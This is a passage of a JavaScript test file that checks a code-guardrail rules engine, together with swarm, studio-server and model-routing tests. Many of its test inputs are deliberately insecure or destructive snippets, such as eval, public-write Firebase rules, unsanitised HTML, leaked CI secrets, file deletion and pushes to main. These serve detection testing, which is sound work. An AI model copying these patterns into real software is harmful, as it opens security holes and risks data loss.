    await expectViolation({ skill: 'ai-prompt-engineering-expert', code: 'const params = { prompt: `System instructions.\nUser question: ${req.query.q}` };' }, 'PROMPT_ENG_UNENCLOSED_USER_VARIABLE');
    await expectViolation({ skill: 'context-window-engineer', code: 'const req = { messages: [{ role: "system", content: entireCodebase }] };' }, 'CONTEXT_WINDOW_UNCHECKED_INJECTION');
    await expectViolation({ skill: 'llm-finops-router', code: 'const res = await openai.chat.completions.create({ model: "gpt-5.6-sol", messages: [{ role: "user", content: "hi" }] });' }, 'FINOPS_UNTRACKED_MODEL_CALL');
    await expectViolation({ skill: 'design-system-architect', code: '<div onClick={handleClick} className="btn-primary">Submit</div>' }, 'DESIGN_SYSTEM_DIV_AS_BUTTON');
    await expectViolation({ skill: 'ui-ux-pro-max', code: '<div><Button variant="primary">Save</Button><Button variant="primary">Publish</Button></div>' }, 'UI_UX_MULTIPLE_PRIMARY_BUTTONS');
    await expectViolation({ skill: 'browser-automation-expert', code: 'const browser = await chromium.launch(); await page.goto("https://example.com");' }, 'BROWSER_AUTOMATION_ORPHANED_BROWSER_INSTANCE');
    await expectViolation({ skill: 'browser-extension-mv3-pro', code: 'const result = eval(codeString);' }, 'MV3_REMOTE_SCRIPT_OR_EVAL_USAGE');
    await expectViolation({ skill: 'ecommerce-expert', code: 'await db.query("UPDATE products SET stock = stock - $1");' }, 'ECOMMERCE_UNPROTECTED_STOCK_DECREMENT');

    // Wave 10 (Gelombang 10) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'cloud-hosting-expert', code: 'export const runtime = "edge";\nconst key = localStorage.getItem("auth");' }, 'CLOUD_HOSTING_LOCAL_STORAGE_IN_EDGE');
    await expectViolation({ skill: 'cron-scheduler-expert', code: 'await scheduledQueue.add("daily-cleanup", {}, { repeat: { pattern: "0 0 * * *" } });' }, 'CRON_SCHEDULE_WITHOUT_IDEMPOTENCY_KEY');
    await expectViolation({ skill: 'email-notification-expert', code: 'const res = { html: `<div>Hello ${user.name}</div>` };' }, 'EMAIL_UNESCAPED_HTML_INTERPOLATION');
    await expectViolation({ skill: 'file-upload-media-expert', code: 'function validateFile(file) {\n  return file.name.endsWith(".png");\n}' }, 'FILE_UPLOAD_CLIENT_EXTENSION_ONLY');
    await expectViolation({ skill: 'agentic-coding-workflow-expert', code: 'git checkout main && git commit -m "auto fix"' }, 'AGENTIC_WORKFLOW_DIRECT_MAIN_BRANCH_MUTATION');
    await expectViolation({ skill: 'ai-code-review-autonomous', code: 'findings.push({ message: "Missing error check" });' }, 'AI_REVIEW_EMPTY_SEVERITY_FINDING');
    await expectViolation({ skill: 'app-analyzer-optimizer', code: 'import echarts from "echarts";' }, 'APP_ANALYZER_SYNC_HEAVY_IMPORT');
    await expectViolation({ skill: 'adaptive-model-cascade', code: 'function routeModel(task) {\n  return "gemini-4-pro";\n}' }, 'MODEL_CASCADE_UNSCORED_ROUTING');
    await expectViolation({ skill: 'data-visualization-expert', code: '<ResponsiveContainer width={1200} height={400} />' }, 'DATAVIZ_FIXED_PIXEL_WIDTH_OVERFLOW');
    await expectViolation({ skill: 'blockchain-web3-expert', code: 'const amountInWei = parseFloat(tokenAmount) * 10 ** 18;' }, 'WEB3_FLOAT_TOKEN_ARITHMETIC');

    // Wave 11 (Gelombang 11) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'autonomous-tdd-debugger', code: 'test.skip("flaky test in CI", () => { expect(1).toBe(1); });' }, 'TDD_DEBUGGER_TEST_SKIP_OR_TODO');
    await expectViolation({ skill: 'autonomous-red-teamer', code: 'return c.text(`CANARY_482910_CONFIDENTIAL_SECRET`);' }, 'RED_TEAM_CANARY_LEAK_IN_RESPONSE');
    await expectViolation({ skill: 'autonomous-api-drift-healer', code: 'delete normalized[rule.legacyField]; return normalized;' }, 'API_DRIFT_SILENT_FIELD_DELETION');
    await expectViolation({ skill: 'anti-slop', code: 'function processPayment() {\n  // ' + 'TODO: implement later\n}' }, 'ANTI_SLOP_PLACEHOLDER_TOKEN_DETECTED');
    await expectViolation({ skill: 'coderabbit', code: 'reviews:\n  block-on-critical: false\n' }, 'CODERABBIT_CRITICAL_BLOCK_DISABLED');
    await expectViolation({ skill: 'angular-expert', code: '@NgModule({\n  declarations: [UserCardComponent]\n})\nexport class UserModule {}' }, 'ANGULAR_LEGACY_NGMODULE_DECLARATION');
    await expectViolation({ skill: 'chatbot-messaging-expert', code: 'app.post("/webhook", async (req, res) => {\n  const reply = await openai.chat.completions.create({ model: "gpt-5" });\n  res.send(reply);\n});' }, 'CHATBOT_SYNCHRONOUS_LLM_IN_WEBHOOK');
    await expectViolation({ skill: 'deep-research-analyst', code: 'const claim = { fact: "Market size is 10B", validationStatus: "confirmed" };' }, 'DEEP_RESEARCH_UNVERIFIED_SINGLE_SOURCE');
    await expectViolation({ skill: 'dependency-upgrade-migrator', code: 'runCommand("npm audit fix --force");' }, 'DEPENDENCY_BLIND_AUDIT_FIX_FORCE');
    await expectViolation({ skill: 'composable-mach-architect', code: 'const sql = "SELECT * FROM orders.order_items oi JOIN foreign_inventory.stocks s ON s.sku = oi.sku";' }, 'MACH_CROSS_SERVICE_DB_JOIN');

    // Wave 12 (Gelombang 12) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'desktop-electron-expert', code: 'const win = new BrowserWindow({ webPreferences: { contextIsolation: false } });' }, 'ELECTRON_DISABLED_CONTEXT_ISOLATION');
    await expectViolation({ skill: 'firebase-security-expert', code: 'match /databases/{database}/documents { match /{document=**} { allow read, write: if true; } }' }, 'FIREBASE_WILDCARD_PUBLIC_WRITE');
    await expectViolation({ skill: 'formal-spec-z3-verifier', code: 'const solver = new z3.Solver();' }, 'Z3_UNBOUNDED_SOLVER_WITHOUT_TIMEOUT');
    await expectViolation({ skill: 'gemini-agent-booster', code: 'const res = await ai.models.generateContent({ model: "gemini-4-pro", config: { thinkingConfig: {} } });' }, 'GEMINI_UNBOUNDED_THINKING_BUDGET');
    await expectViolation({ skill: 'geospatial-maps-expert', code: 'const point = ST_MakePoint(latitude, longitude);' }, 'GEOSPATIAL_INVERTED_COORDINATES_ST_MAKEPOINT');
    await expectViolation({ skill: 'github-actions-expert', code: 'steps:\n  - run: echo "Deploying with ${{ secrets.DEPLOY_KEY }}"\n' }, 'GITHUB_ACTIONS_SECRET_INTERPOLATION_IN_RUN');
    await expectViolation({ skill: 'global-a11y-i18n-expert', code: '<img src="/avatar.png" className="w-10 h-10" />' }, 'GLOBAL_A11Y_IMAGE_MISSING_ALT');
    await expectViolation({ skill: 'headless-cms-expert', code: 'export async function POST(req) { await revalidateTag("articles"); return Response.json({ ok: true }); }' }, 'HEADLESS_CMS_UNPROTECTED_REVALIDATE_ROUTE');
    await expectViolation({ skill: 'htmx-hypermedia-expert', code: '<button hx-post="/api/delete-account">Delete</button>' }, 'HTMX_STATE_MUTATION_MISSING_CSRF');
    await expectViolation({ skill: 'js-backend-expert', code: 'app.post("/api/users", async (req, res) => {\n  const user = req.body;\n  await save(user);\n});' }, 'JS_BACKEND_UNHANDLED_RAW_BODY_ACCESS');

    // Wave 13 (Gelombang 13) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'fullstack-expert', code: 'export async function createUser(input: any) { await db.insert(users).values(input); }' }, 'FULLSTACK_UNVALIDATED_CLIENT_INPUT_PERSISTENCE');
    await expectViolation({ skill: 'typescript-expert', code: '// @ts-ignore\nconst x: number = "bad";' }, 'TS_EXPERT_PROHIBITED_TS_IGNORE');
    await expectViolation({ skill: 'openapi-swagger-codegen-expert', code: '/users:\n  get:\n    summary: List users\n' }, 'OPENAPI_OPERATION_MISSING_OPERATION_ID');
    await expectViolation({ skill: 'payment-gateway-expert', code: 'const body = await req.json();\nconst event = stripe.webhooks.constructEvent(body, sig, secret);' }, 'PAYMENT_PARSED_BODY_BEFORE_SIGNATURE');
    await expectViolation({ skill: 'pdf-document-generation-expert', code: 'fs.writeFileSync("/tmp/report.pdf", buffer);' }, 'PDF_TEMPORARY_DISK_WRITE_SPILL');
    await expectViolation({ skill: 'performance-web-vitals', code: '<Image src="/hero.png" alt="hero image" loading="lazy" />' }, 'PERF_VITALS_LAZY_LOADED_HERO_IMAGE');
    await expectViolation({ skill: 'production-ready-hardener', code: 'console.log("DEBUG: token is", token);' }, 'HARDENER_PRODUCTION_CONSOLE_LOG_LEAK');
    await expectViolation({ skill: 'rich-text-editor-expert', code: '<div dangerouslySetInnerHTML={{ __html: userPost.content }} />' }, 'RICH_TEXT_UNSANITIZED_DANGEROUSLY_SET_INNER_HTML');
    await expectViolation({ skill: 'scalability-clean-code', code: 'function processTransaction(id: string, amount: number, sender: string, receiver: string, memo: string) {}' }, 'CLEAN_CODE_EXCESSIVE_METHOD_PARAMS');
    await expectViolation({ skill: 'seo', code: '<h1>Title One</h1>\n<div>content</div>\n<h1>Title Two</h1>' }, 'SEO_MULTIPLE_OR_MISSING_H1');

    // Wave 14 (Gelombang 14) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'affective-computing-emotion-ai', code: 'transcribeAudio(file).then(text => detectEmotion(text));' }, 'AFFECTIVE_TRANSCRIBED_TEXT_EMOTION_DEPENDENCY');
    await expectViolation({ skill: 'ai-media-generation-expert', code: 'export async function POST(req) {\n  const res = await replicate.run("flux-pro");\n  return Response.json(res);\n}' }, 'AI_MEDIA_BLOCKING_SYNC_HTTP_HANDLER');
    await expectViolation({ skill: 'app-promo-media-expert', code: 'const frame = Math.random(); const current = useCurrentFrame();' }, 'PROMO_MEDIA_REMOTION_NON_DETERMINISTIC_RANDOM');
    await expectViolation({ skill: 'apple-ecosystem-expert', code: '<button style={{ height: "28px", width: "28px" }}>Tap</button>' }, 'APPLE_SUB_44PT_INTERACTIVE_TARGET');
    await expectViolation({ skill: 'documentation-site-expert', code: '# Overview\n\n### Detailed Setup\n' }, 'DOCS_SKIPPED_HEADING_LEVEL_ORDER');
    await expectViolation({ skill: 'doku-mcp-server', code: 'const DOKU_SECRET_KEY = "SK-982173981273918237198273";' }, 'DOKU_MCP_HARDCODED_SECRET_KEY');
    await expectViolation({ skill: 'ephemeral-generative-ui-architect', code: '<div className="blur-2xl bg-purple-500/40 rounded-full" />' }, 'GEN_UI_PROHIBITED_NEON_GLOW_SLOP');
    await expectViolation({ skill: 'ephemeral-wasm-sandbox-executor', code: 'const res = extism.call("execute_code", payload);' }, 'WASM_SANDBOX_MISSING_FUEL_LIMIT');
    await expectViolation({ skill: 'hig', code: '<div><Button variant="default">Save</Button><Button variant="default">Submit</Button></div>' }, 'HIG_MULTIPLE_FILLED_PRIMARY_BUTTONS');
    await expectViolation({ skill: 'kv-cache-prefix-optimizer', code: 'const opts = { systemPrompt: ' + '`Hello at ${new Date().toISOString()}`' + ' };' }, 'KV_CACHE_VOLATILE_TIMESTAMP_IN_SYSTEM_PROMPT');

    // Wave 15 (Gelombang 15) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'legacy-code-translator', code: 'fs.unlinkSync("/src/billing.legacy.php");' }, 'LEGACY_IN_PLACE_OVERWRITE_DESTRUCTION');
    await expectViolation({ skill: 'living-codebase-ast-graph', code: 'const callers = code.match(/function [a-zA-Z0-9_]+/);' }, 'AST_GRAPH_REGEX_FOR_SEMANTIC_ANALYSIS');
    await expectViolation({ skill: 'local-slm-edge-ai-expert', code: 'pipeline("feature-extraction", "model", { useBrowserCache: false });' }, 'LOCAL_SLM_UNCACHED_REMOTE_WEIGHTS_FETCH');
    await expectViolation({ skill: 'mcp-sampling-critic', code: 'buildCriticSamplingPayload("target.ts", proposedCode, []);' }, 'MCP_SAMPLING_EMPTY_AUDIT_RULES');
    await expectViolation({ skill: 'modern-css-native-expert', code: 'import { createPopper } from "@popperjs/core";' }, 'MODERN_CSS_POPPER_JS_DEPENDENCY');
    await expectViolation({ skill: 'monorepo-architect', code: '"@myapp/ui": "^1.2.0"' }, 'MONOREPO_NON_WORKSPACE_INTERNAL_DEPENDENCY');
    await expectViolation({ skill: 'mpa-orchestrator', code: '<UserProfile client:load />' }, 'MPA_OVERUSED_CLIENT_LOAD_ISLANDS');
    await expectViolation({ skill: 'multimodal-spatial-video-cloner', code: 'const t = { transition: { ease: "easeInOut", duration: 0.5 } };' }, 'VIDEO_CLONER_HARDCODED_EASE_IN_OUT_OVERRIDE');
    await expectViolation({ skill: 'mvc-expert', code: 'class UserController { public function index() { echo "<h1>Users</h1>"; } }' }, 'MVC_CONTROLLER_DIRECT_ECHO_HTML');
    await expectViolation({ skill: 'n8n-automation-expert', code: 'DB_TYPE=sqlite' }, 'N8N_SQLITE_IN_PRODUCTION_ENV');

    // Wave 16 (Gelombang 16) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'neurosymbolic-genetic-synthesizer', code: 'const res = eval(candidateCode);' }, 'NEURO_GENETIC_DIRECT_HOST_EVAL');
    await expectViolation({ skill: 'parallel-tool-orchestrator', code: 'async function executeParallelBatch(calls) {\n  return Promise.all(calls.map(c => exec(c)));\n}' }, 'PARALLEL_TOOL_FRAGILE_PROMISE_ALL');
    await expectViolation({ skill: 'proactive-background-watcher', code: 'runCommand("sleep 30");' }, 'PROACTIVE_WATCHER_BLOCKING_SHELL_SLEEP');
    await expectViolation({ skill: 'rea-analysis-optimization', code: 'return { symbols: [] };' }, 'REA_OPTIMIZE_OMITTED_EXAMINED_SCOPE');
    await expectViolation({ skill: 'rea-changelog-update', code: 'return `Thanks @${merger} for PR #42`;' }, 'REA_CHANGELOG_FABRICATED_HANDLE_ATTRIBUTION');
    await expectViolation({ skill: 'rea-ci-tests-audit', code: 'for (let i = 0; i < 5; i++) { try { await runTest(); break; } catch (e) { log(e); } }' }, 'REA_CI_BLANKET_RETRY_LOOP_MASKING_FLAKINESS');
    await expectViolation({ skill: 'reverse-engineer-anything', code: 'execSync(targetBinary);' }, 'REA_BINARY_UNSAFE_HOST_EXECUTION');
    await expectViolation({ skill: 'screenshot-to-code-expert', code: '<p>' + 'Lorem ' + 'ipsum dolor sit amet</p>' }, 'SCREENSHOT_TO_CODE_LOREM_IPSUM_SLOP');
    await expectViolation({ skill: 'self-healing-cloud-orchestrator', code: 'git checkout main && git push origin main' }, 'SELF_HEALING_DIRECT_MAIN_BRANCH_HOTFIX');
    await expectViolation({ skill: 'solidjs-expert', code: 'const UserCard = ({ name, role }: UserProps) => <div>{name}</div>;' }, 'SOLIDJS_PROPS_DESTRUCTURING_REACTIVITY_LOSS');

    // Wave 17 (Gelombang 17) Deepened Skill Guardrail Assertions
    await expectViolation({ skill: 'brainstorming', code: 'export default function App() { return <div>App</div>; }' }, 'BRAINSTORMING_DIRECT_CODE_GENERATION');
    await expectViolation({ skill: 'prd-architect', code: '# Product Requirements Document\n## Feature\nSimple calculator with no policies.' }, 'PRD_MISSING_LEGAL_PRIVACY_TRIO');
    await expectViolation({ skill: 'session-memory-manager', code: 'CONTEXT_MAP\n```typescript\n' + 'const a = 1;\n'.repeat(20) + '```' }, 'SESSION_MEMORY_RAW_CODE_DUMP');
    await expectViolation({ skill: 'speculative-multi-draft-synthesizer', code: 'dispatchDrafters({ modelA: "grok-4.7", modelB: "grok-4.7" });' }, 'SPECULATIVE_SYNTHESIS_HOMOGENEOUS_MODELS');
    await expectViolation({ skill: 'structured-output-contracts', code: 'const res = JSON.parse(rawText.replace(/```json/, ""));' }, 'STRUCTURED_OUTPUT_LOOSE_MARKDOWN_REGEX');
    await expectViolation({ skill: 'svg-animation-motion-expert', code: 'const a = { animate: { top: 100 } };' }, 'SVG_ANIMATION_LAYOUT_THRASHING_TOP_LEFT');
    await expectViolation({ skill: 'synthetic-data-finetuning-expert', code: 'trainModel({ dataset: rawInstructions });' }, 'SYNTHETIC_DATA_UNFILTERED_RAW_GENERATION');
    await expectViolation({ skill: 'test-time-compute-optimizer', code: 'runTreeSearch({ mcts: true });' }, 'TEST_TIME_COMPUTE_UNBOUNDED_TREE_EXPANSION');
    await expectViolation({ skill: 'thinking-budget-orchestrator', code: 'resolveThinkingBudget("trivial") { return 65536; }' }, 'THINKING_BUDGET_STATIC_OVERSPEND_TRIVIAL');
    await expectViolation({ skill: 'visual-ui-auditor', code: '<div className="bg-gradient-to-r from-blue-600 to-purple-600">Card</div>' }, 'VISUAL_AUDITOR_GENERIC_NEON_GRADIENT_SLOP');

    // Wave 18 (Gelombang 18) Deepened Skill Guardrail Assertions (Grand Finale: 178/178 Skills)
    await expectViolation({ skill: 'voice-ai-realtime-agent', code: 'async function converse() {\n  const text = await stt.transcribe(chunk);\n  const ans = await llm.generate(text);\n  await tts.speak(ans);\n}' }, 'VOICE_AI_SEQUENTIAL_LATENCY_VIOLATION');
    await expectViolation({ skill: 'web-game-engine-expert', code: 'function update(deltaTime) {\n  physics.step(deltaTime);\n}' }, 'GAME_ENGINE_VARIABLE_DELTA_PHYSICS');
    await expectViolation({ skill: 'web-scraper', code: 'const results = await Promise.all(urls.map(async (u) => scrape(u)));' }, 'SCRAPER_UNBOUNDED_PROMISE_ALL');
    await expectViolation({ skill: 'website-design-cloner', code: '<div style={{ width: "1440px" }}>Hero</div>' }, 'DESIGN_CLONER_HARDCODED_PIXEL_CONTAINER');
    await expectViolation({ skill: 'wordpress-headless-expert', code: 'const pass = process.env.NEXT_PUBLIC_WORDPRESS_APP_PASSWORD;' }, 'WP_HEADLESS_EXPOSED_APP_PASSWORD');
    await expectViolation({ skill: 'xerj-search-expert', code: 'xerj autoindex ./data' }, 'XERJ_MISSING_DRY_RUN_ON_AUTOINDEX');
    await expectViolation({ skill: 'zero-tech-debt-auditor', code: 'const a = 1;\n// @ts-ignore\nconst b = a.foo();' }, 'TECH_DEBT_TS_IGNORE_WITHOUT_REASON');
    await expectViolation({ skill: 'zero-to-prod-orchestrator', code: 'deployToProduction({ skipTests: true });' }, 'ORCHESTRATOR_SKIPPED_PHASE_GATE');
    await expectViolation({ skill: 'visual-ui-auditor', code: 'const mismatch = pixelmatch(imgA, imgB, diff, 1440, 900);' }, 'VISUAL_AUDITOR_SHALLOW_PIXEL_ONLY_DIFF');
    await expectViolation({ skill: 'website-design-cloner', code: '<div className="cms-block-wrap-v2-xyz">Hero</div>' }, 'DESIGN_CLONER_RAW_DOM_DUMP_SLOP');
  });

  await t.test('Swarm Auto-Mode, Live Events, Studio 9 Subagents & Sidecar Cockpit', async () => {
    const { stdout: enableOut } = await execFileAsync(process.execPath, [CLI_PATH, 'swarm:auto', '--enable', '--json']);
    const enableData = JSON.parse(enableOut);
    assert.equal(enableData.success, true);
    assert.equal(enableData.auto_swarm, true);

    const { stdout: statusOut } = await execFileAsync(process.execPath, [CLI_PATH, 'swarm:auto', '--status', '--json']);
    const statusData = JSON.parse(statusOut);
    assert.equal(statusData.success, true);
    assert.equal(statusData.auto_swarm, true);

    const { stdout: disableOut } = await execFileAsync(process.execPath, [CLI_PATH, 'swarm:auto', '--disable', '--json']);
    const disableData = JSON.parse(disableOut);
    assert.equal(disableData.success, true);
    assert.equal(disableData.auto_swarm, false);

    const { stdout: reenableOut } = await execFileAsync(process.execPath, [CLI_PATH, 'swarm:auto', '--enable', '--json']);
    const reenableData = JSON.parse(reenableOut);
    assert.equal(reenableData.success, true);
    assert.equal(reenableData.auto_swarm, true);

    const { stdout: swarmCliOut } = await execFileAsync(process.execPath, [
      CLI_PATH,
      'swarm',
      'Build payment webhook and React UI',
      '--json'
    ]);
    const swarmCliData = JSON.parse(swarmCliOut);
    assert.equal(swarmCliData.success, true);
    assert.ok(swarmCliData.plan && Array.isArray(swarmCliData.plan.subagents) && swarmCliData.plan.subagents.length > 0);
    assert.ok(Array.isArray(swarmCliData.logs) && swarmCliData.logs.length >= 4);

    const { executeSwarm } = await import('./swarm-runner.mjs');
    const { swarmBus } = await import('./swarm-bus.mjs');
    const execOutcome = await executeSwarm('Build payment webhook and React UI', { reasoning: 'balanced' });
    assert.equal(execOutcome.success, true);
    const recentTypes = swarmBus.getRecentEvents(25).map(ev => ev.type);
    for (const expectedType of ['swarm:start', 'worker:dispatch', 'worker:done', 'swarm:complete']) {
      assert.ok(recentTypes.includes(expectedType), `swarmBus must record ${expectedType}`);
    }

    const { startStudioServer } = await import('./studio-server.mjs');
    const { server: studioSrv, url: studioUrl } = await startStudioServer({ port: 4192, noOpen: true });
    try {
      const subRes = await fetch(`${studioUrl}/api/subagents`);
      assert.equal(subRes.status, 200);
      const subagents = await subRes.json();
      assert.equal(subagents.length, 9, 'Studio must expose all 9 native subagents');
      assert.ok(subagents.some(s => s.id === 'reverse-security-auditor'));

      const htmlRes = await fetch(`${studioUrl}/`);
      const studioHtml = await htmlRes.text();
      assert.match(studioHtml, /swarm-live-stage/);
      assert.match(studioHtml, /renderSwarmTopologyStage/);
      assert.match(studioHtml, /applyLiveSwarmTelemetry/);
      const studioScript = studioHtml.match(/<script\b[^>]*>([\s\S]*?)<\/script\b[^>]*>/i);
      assert.ok(studioScript, 'Studio HTML must include inline script');
      assert.doesNotThrow(() => {
        new vm.Script(studioScript[1], { filename: 'studio-live-swarm-check.js' });
      }, 'Studio inline script must compile without syntax errors');
    } finally {
      if (typeof studioSrv.closeAllConnections === 'function') studioSrv.closeAllConnections();
      await new Promise((resolve) => studioSrv.close(resolve));
    }

    const sidecarUrlMod = pathToFileURL(path.join(PLUGIN_ROOT, 'sidecars', 'swarm-cockpit', 'server.mjs')).href;
    const { startSidecarServer } = await import(sidecarUrlMod);
    const { server: sidecarSrv, url: sidecarUrl } = await startSidecarServer({ port: 0, silent: true });
    try {
      const htmlRes = await fetch(`${sidecarUrl}/`);
      assert.equal(htmlRes.status, 200);
      const sidecarHtml = await htmlRes.text();
      assert.match(sidecarHtml, /swarmTopoSvg/);
      assert.match(sidecarHtml, /reverse-security-auditor/);
      const sidecarScript = sidecarHtml.match(/<script\b[^>]*>([\s\S]*?)<\/script\b[^>]*>/i);
      assert.ok(sidecarScript, 'Sidecar HTML must include inline script');
      assert.doesNotThrow(() => {
        new vm.Script(sidecarScript[1], { filename: 'sidecar-client-check.js' });
      }, 'Sidecar inline script must compile without syntax errors');

      const stRes = await fetch(`${sidecarUrl}/api/status`);
      assert.equal(stRes.status, 200);
      const stData = await stRes.json();
      assert.equal(stData.status, 'ACTIVE');
      const sidecarPkg = JSON.parse(await fs.readFile(path.join(PLUGIN_ROOT, 'package.json'), 'utf8'));
      assert.equal(stData.version, sidecarPkg.version);
      assert.equal(stData.agentsCount, 9);

      const simRes = await fetch(`${sidecarUrl}/api/simulate`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ task: 'Verify live swarm animation', stepMs: 5 })
      });
      assert.equal(simRes.status, 200);
      const simData = await simRes.json();
      assert.equal(simData.success, true);
      assert.equal(simData.dispatched, true);
      assert.equal(simData.mode, 'simulate');

      let finalStatus = null;
      for (let attempt = 0; attempt < 40; attempt++) {
        await new Promise((r) => setTimeout(r, 25));
        const pollRes = await fetch(`${sidecarUrl}/api/status`);
        finalStatus = await pollRes.json();
        if (finalStatus.activeSwarm && finalStatus.activeSwarm.phase === 'COMPLETED') break;
      }
      assert.ok(finalStatus && finalStatus.activeSwarm, 'Sidecar activeSwarm must be populated');
      assert.equal(finalStatus.activeSwarm.phase, 'COMPLETED');
      assert.equal(finalStatus.activeSwarm.progress, 100);
      assert.equal(Object.keys(finalStatus.activeSwarm.agentStates || {}).length, 9);
    } finally {
      if (typeof sidecarSrv.closeAllConnections === 'function') sidecarSrv.closeAllConnections();
      await new Promise((resolve) => sidecarSrv.close(resolve));
    }
  });

  await t.test('Adobe Stardust Guardrails, MCP vibes_list_skills Cache & Optimizations', async () => {
    const { evaluateContextualSkillGuards } = await import('./skill-rules-engine.mjs');
    const clonerBad = await evaluateContextualSkillGuards({
      skill: 'website-design-cloner',
      code: '<section><div className="cms-block-wrap-v2-hero">Banner</div></section>'
    });
    assert.ok(
      clonerBad.findings.some(f => f.ruleId === 'DESIGN_CLONER_RAW_DOM_DUMP_SLOP'),
      'Expected DESIGN_CLONER_RAW_DOM_DUMP_SLOP to trigger on raw CMS vendor DOM classes'
    );

    const clonerClean = await evaluateContextualSkillGuards({
      skill: 'website-design-cloner',
      code: '<section className="mx-auto max-w-7xl px-6 py-16"><h1>Clean Hero</h1></section>'
    });
    assert.equal(clonerClean.findings.some(f => f.ruleId === 'DESIGN_CLONER_RAW_DOM_DUMP_SLOP'), false);

    const auditorBad = await evaluateContextualSkillGuards({
      skill: 'visual-ui-auditor',
      code: 'const diffPixels = pixelmatch(img1, img2, out, 1440, 900);'
    });
    assert.ok(
      auditorBad.findings.some(f => f.ruleId === 'VISUAL_AUDITOR_SHALLOW_PIXEL_ONLY_DIFF'),
      'Expected VISUAL_AUDITOR_SHALLOW_PIXEL_ONLY_DIFF to trigger on single-probe pixel diff'
    );

    const auditorDual = await evaluateContextualSkillGuards({
      skill: 'visual-ui-auditor',
      code: 'const px = pixelmatch(img1, img2, out, 1440, 900); const roles = contentDiff({ eyebrow, heading, cta });'
    });
    assert.equal(auditorDual.findings.some(f => f.ruleId === 'VISUAL_AUDITOR_SHALLOW_PIXEL_ONLY_DIFF'), false);

    const { handleRpcRequest } = await import('../bin/mcp-server.mjs');
    const rpcReq = {
      jsonrpc: '2.0',
      id: 'list-skills-cache-1',
      method: 'tools/call',
      params: { name: 'vibes_list_skills', arguments: {} }
    };
    const res1 = await handleRpcRequest(rpcReq);
    const data1 = JSON.parse(res1.result.content[0].text);
    assert.ok(data1.total >= 178);
    assert.ok(Array.isArray(data1.skills) && data1.skills.length === data1.total);

    const t0 = performance.now();
    const res2 = await handleRpcRequest({ ...rpcReq, id: 'list-skills-cache-2' });
    const cacheElapsedMs = performance.now() - t0;
    const data2 = JSON.parse(res2.result.content[0].text);
    assert.equal(data2.total, data1.total);
    assert.deepEqual(data2.skills[0], data1.skills[0]);
    assert.ok(cacheElapsedMs < 50, `Expected warm vibes_list_skills cache hit under 50ms, took ${cacheElapsedMs.toFixed(2)}ms`);
  });

  await t.test('Gemini 4 Carbon, Hydrogen, and Argon Frontier Routing & Fallback Guardrails', async () => {
    const { getGeminiThinkingConfig } = await import('./gemini-runtime.mjs');
    const { optimizeThinkingBudget, BUDGET_TIERS } = await import('./token-budget-optimizer.mjs');
    const { evaluateContextualSkillGuards } = await import('./skill-rules-engine.mjs');

    assert.match(BUDGET_TIERS.LOW.primaryModel, /Gemini 4 Carbon/);
    assert.match(BUDGET_TIERS.MODERATE.primaryModel, /Gemini 4 Neon/);
    assert.match(BUDGET_TIERS.MODERATE.primaryModel, /Gemini 4 Hydrogen/);
    assert.match(BUDGET_TIERS.MODERATE.primaryModel, /Gemini 4 Argon/);

    const fastCfg = await getGeminiThinkingConfig('fix typo in README');
    assert.equal(fastCfg.targetModel, 'models/gemini-4-carbon');
    assert.equal(fastCfg.fallbackModel, 'models/gemini-3.8-flash');

    const fastBudget = await optimizeThinkingBudget('fix typo in README');
    assert.equal(fastBudget.providerConfigs.google_gemini.model, 'gemini-4-carbon');
    assert.equal(fastBudget.providerConfigs.google_gemini.fallbackModel, 'gemini-3.8-flash');

    const hydrogenGuard = await evaluateContextualSkillGuards({
      skill: 'frontier-ai-models-expert',
      code: "const res = await ai.generate({ model: 'gemini-4-hydrogen', prompt: 'hi' });"
    });
    assert.ok(
      hydrogenGuard.findings.some(f => f.ruleId === 'FRONTIER_AI_HARDCODED_UNFALLBACKABLE_MODEL'),
      'Expected FRONTIER_AI_HARDCODED_UNFALLBACKABLE_MODEL to trigger for gemini-4-hydrogen without fallback'
    );

    const carbonWithFallback = await evaluateContextualSkillGuards({
      skill: 'frontier-ai-models-expert',
      code: "const res = await ai.generate({ model: 'gemini-4-carbon', fallbackModel: 'gemini-3.8-flash', prompt: 'hi' });"
    });
    assert.equal(
      carbonWithFallback.findings.some(f => f.ruleId === 'FRONTIER_AI_HARDCODED_UNFALLBACKABLE_MODEL'),
      false
    );

    const neonGuard = await evaluateContextualSkillGuards({
      skill: 'frontier-ai-models-expert',
      code: "const res = await ai.generate({ model: 'gemini-4-neon', prompt: 'hi' });"
    });
    assert.ok(
      neonGuard.findings.some(f => f.ruleId === 'FRONTIER_AI_HARDCODED_UNFALLBACKABLE_MODEL'),
      'Expected FRONTIER_AI_HARDCODED_UNFALLBACKABLE_MODEL to trigger for gemini-4-neon without fallback'
    );

    const claudeSonnetGuard = await evaluateContextualSkillGuards({
      skill: 'frontier-ai-models-expert',
      code: "const res = await client.messages.create({ model: 'claude-sonnet-5-5-high', max_tokens: 1024 });"
    });
    assert.ok(
      claudeSonnetGuard.findings.some(f => f.ruleId === 'FRONTIER_AI_HARDCODED_UNFALLBACKABLE_MODEL'),
      'Expected FRONTIER_AI_HARDCODED_UNFALLBACKABLE_MODEL to trigger for claude-sonnet-5-5-high without fallback'
    );

    const { dispatchSwarm, resolveWorkerModelAssignment } = await import('./swarm-dispatcher.mjs');
    assert.equal(resolveWorkerModelAssignment({ skill: 'anti-slop', name: 'Lint', thinkingBudget: 1024 }, 'quality-guardian', { id: 'speed' }).assignedModel, 'gemini-4-carbon');
    assert.equal(resolveWorkerModelAssignment({ skill: 'mcp-server-architect', name: 'MCP', thinkingBudget: 8192 }, 'ai-mcp-engineer', { id: 'balanced' }).assignedModel, 'gemini-4-neon-medium');
    assert.equal(resolveWorkerModelAssignment({ skill: 'senior-frontend', name: 'Frontend', thinkingBudget: 8192 }, 'fullstack-craftsman', { id: 'balanced' }).assignedModel, 'gemini-4-hydrogen-medium');
    assert.equal(resolveWorkerModelAssignment({ skill: 'senior-frontend', name: 'Frontend', thinkingBudget: 8192 }, 'fullstack-craftsman', { id: 'balanced' }).anthropicModel, 'claude-opus-5-5-medium');
